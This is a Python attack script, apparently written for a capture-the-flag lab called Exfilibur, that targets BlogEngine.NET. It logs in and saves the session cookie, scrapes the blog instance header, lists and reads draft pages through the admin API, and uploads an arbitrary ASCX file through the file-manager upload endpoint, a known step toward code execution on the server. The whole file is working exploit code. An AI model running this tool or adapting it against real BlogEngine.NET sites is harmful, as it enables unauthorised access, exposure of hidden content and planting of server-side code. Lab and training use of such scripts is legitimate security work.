#!/usr/bin/env python3
"""Use only against the temporary Exfilibur BlogEngine.NET lab."""

import argparse
from getpass import getpass
from http.cookiejar import MozillaCookieJar
from pathlib import Path
import re

from bs4 import BeautifulSoup
import requests


def session_for(cookie_path: Path) -> requests.Session:
    session = requests.Session()
    session.trust_env = False
    session.cookies = MozillaCookieJar(str(cookie_path))
    if cookie_path.exists():
        session.cookies.load(ignore_discard=True, ignore_expires=True)
    return session


def instance_header(session: requests.Session, base: str) -> dict[str, str]:
    response = session.get(base + "admin/admin.res.axd", timeout=15)
    response.raise_for_status()
    match = re.search(r"BlogInstanceId:\s*'([^']+)'", response.text)
    if not match:
        raise RuntimeError("BlogInstanceId not found in admin.res.axd")
    return {"x-blog-instance": match.group(1)}


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("target", help="Lab Machine IP")
    parser.add_argument("action", choices=("login", "draft-pages", "read-page", "upload"))
    parser.add_argument("--cookie", type=Path, default=Path("exfilibur.cookies"))
    parser.add_argument("--user", default="guest")
    parser.add_argument("--id", help="Page ID for read-page")
    parser.add_argument("--file", type=Path, help="ASCX path for upload")
    parser.add_argument("--remote-name", help="Name stored by the blog file manager")
    args = parser.parse_args()

    base = f"http://{args.target}/blog/"
    session = session_for(args.cookie)

    if args.action == "login":
        login_url = base + "Account/login.aspx"
        response = session.get(login_url, timeout=15)
        response.raise_for_status()
        form = BeautifulSoup(response.text, "html.parser").find("form")
        if form is None:
            raise RuntimeError("Login form not found")
        data = {
            item.get("name"): item.get("value", "")
            for item in form.find_all("input")
            if item.get("name")
        }
        password = getpass(f"Password for {args.user}: ")
        for name in list(data):
            if name.endswith("UserName"):
                data[name] = args.user
            elif name.endswith("Password"):
                data[name] = password
            elif name.endswith("LoginButton"):
                data[name] = "Log in"
        session.post(login_url, data=data, timeout=15).raise_for_status()
        admin = session.get(base + "admin/", timeout=15)
        admin.raise_for_status()
        title = BeautifulSoup(admin.text, "html.parser").title
        if title is None or f"({args.user})" not in title.get_text():
            raise RuntimeError("Login was not confirmed in the admin page")
        session.cookies.save(ignore_discard=True, ignore_expires=True)
        print(f"Authenticated as {args.user}; cookie saved to {args.cookie}")
        return

    headers = instance_header(session, base)
    if args.action == "draft-pages":
        response = session.get(base + "api/dashboard", headers=headers, timeout=15)
        response.raise_for_status()
        for page in response.json().get("DraftPages", []):
            print(f"{page['Id']}  {page['Title']}")
    elif args.action == "read-page":
        if not args.id:
            parser.error("read-page requires --id")
        response = session.get(base + "api/pages/" + args.id, headers=headers, timeout=15)
        response.raise_for_status()
        print(BeautifulSoup(response.json().get("Content", ""), "html.parser").get_text("\n", strip=True))
    elif args.action == "upload":
        if not args.file:
            parser.error("upload requires --file")
        remote_name = args.remote_name or args.file.name
        mime = "text/plain" if remote_name.lower().endswith(".ascx") else "application/octet-stream"
        with args.file.open("rb") as payload:
            response = session.post(
                base + "api/upload",
                params={"action": "filemgr", "dirPath": "~/App_Data/files"},
                files={"file": (remote_name, payload, mime)},
                headers=headers,
                timeout=20,
            )
        response.raise_for_status()
        print(response.status_code, response.text)


if __name__ == "__main__":
    main()
